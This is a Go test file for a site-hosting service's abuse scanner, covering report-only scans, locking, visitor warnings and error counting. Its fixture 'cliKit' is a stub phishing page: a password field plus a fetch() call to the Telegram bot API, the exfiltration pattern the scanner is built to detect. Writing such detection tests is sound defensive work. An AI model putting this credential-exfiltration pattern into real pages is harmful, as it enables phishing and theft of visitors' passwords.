package main

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ittrail/sitebin.io/internal/abuse"
	"github.com/ittrail/sitebin.io/internal/store"
)

const cliKit = `<title>Account Verification</title><input type="password"><script>fetch("https://api.telegram.org/bot1:a/sendMessage")</script>`

// sitesFromBefore makes a kit site, a trusted site with the same kit and a
// clean one, as they would be on disk from before the scanner.
func sitesFromBefore(t *testing.T, st *store.Store) (kit, trusted, clean *store.Site) {
	t.Helper()
	st.SetScanner(nil)
	kit, _, _ = st.Create()
	st.SaveFile(kit, "index.html", strings.NewReader(cliKit))
	trusted, _, _ = st.Create()
	st.SetTrusted(trusted, true)
	st.SaveFile(trusted, "index.html", strings.NewReader(cliKit))
	clean, _, _ = st.Create()
	st.SaveFile(clean, "index.html", strings.NewReader("<p>hello</p>"))
	st.SetScanner(abuse.NewLoader(""))
	return kit, trusted, clean
}

func TestCLIScanReportsWithoutWriting(t *testing.T) {
	st := cliStore(t)
	kit, trusted, clean := sitesFromBefore(t, st)
	var out bytes.Buffer
	if err := scanSites(st, &out, "", true, false); err != nil {
		t.Fatal(err)
	}
	o := out.String()
	if !strings.Contains(o, kit.ViewID) || !strings.Contains(o, "telegram-bot-api") || !strings.Contains(o, "would be HELD") {
		t.Errorf("report:\n%s", o)
	}
	if !strings.Contains(o, trusted.ViewID) || !strings.Contains(o, store.DecisionTrusted) || strings.Contains(o, clean.ViewID) {
		t.Errorf("report:\n%s", o)
	}
	if !strings.Contains(o, "1 would be held") {
		t.Errorf("summary:\n%s", o)
	}
	for _, s := range []*store.Site{kit, trusted} {
		got, _ := st.ByViewID(s.ViewID)
		if got.Meta.Locked != nil || got.Meta.Abuse != nil {
			t.Errorf("a report-only scan wrote to %s", s.ViewID)
		}
	}
}

func TestCLIScanLocks(t *testing.T) {
	st := cliStore(t)
	kit, trusted, _ := sitesFromBefore(t, st)
	var out bytes.Buffer
	if err := scanSites(st, &out, kit.EditID, false, true); err != nil {
		t.Fatal(err)
	}
	got, _ := st.ByViewID(kit.ViewID)
	if got.Meta.Locked == nil || got.Meta.Locked.By != store.LockByScanner || got.Meta.Abuse.Findings[0].Source != store.FindingScan {
		t.Fatalf("after --lock: %+v", got.Meta)
	}
	if !strings.Contains(out.String(), "now HELD") {
		t.Errorf("output:\n%s", out.String())
	}
	out.Reset()
	scanSites(st, &out, "", true, true)
	if got, _ := st.ByViewID(trusted.ViewID); got.Meta.Locked != nil {
		t.Error("--lock locked a trusted site")
	}
	if err := scanSites(st, &out, "nosuchsite", false, false); err == nil {
		t.Error("an unknown site is an error")
	}
}

// A page that asks for a password is listed on an untrusted site, where it
// means something, and --lock sets its visitors' warning.
func TestCLIScanWarns(t *testing.T) {
	st := cliStore(t)
	asks, _, _ := st.Create()
	trusted, _, _ := st.Create()
	st.SetTrusted(trusted, true)
	for _, s := range []*store.Site{asks, trusted} {
		if err := os.WriteFile(filepath.Join(s.ContentDir(), "index.html"), []byte(`<input type="password">`), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	var out bytes.Buffer
	if err := scanSites(st, &out, "", true, false); err != nil {
		t.Fatal(err)
	}
	o := out.String()
	if !strings.Contains(o, asks.ViewID) || !strings.Contains(o, "would be given the "+store.DecisionWarned) || !strings.Contains(o, "1 would be warned about") {
		t.Errorf("report:\n%s", o)
	}
	if strings.Contains(o, trusted.ViewID) {
		t.Errorf("a trusted site's login is nobody's business:\n%s", o)
	}
	if got, _ := st.ByViewID(asks.ViewID); got.Meta.VisitorWarning != nil {
		t.Error("a report-only scan set a warning")
	}
	scanSites(st, &out, "", true, true)
	if got, _ := st.ByViewID(asks.ViewID); got.Meta.VisitorWarning == nil || got.Meta.Locked != nil {
		t.Errorf("after --lock: warning %v, lock %+v", got.Meta.VisitorWarning, got.Meta.Locked)
	}
}

// A site that cannot be scanned is not counted as one that was.
func TestCLIScanCountsWhatItCouldNotScan(t *testing.T) {
	st := cliStore(t)
	_, _, clean := sitesFromBefore(t, st)
	if err := os.RemoveAll(clean.ContentDir()); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(clean.ContentDir(), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	var out bytes.Buffer
	if err := scanSites(st, &out, "", true, false); err != nil {
		t.Fatal(err)
	}
	if o := out.String(); !strings.Contains(o, "2 site(s) scanned") || !strings.Contains(o, "1 site(s) could not be scanned (errors above).") {
		t.Errorf("report:\n%s", o)
	}
}
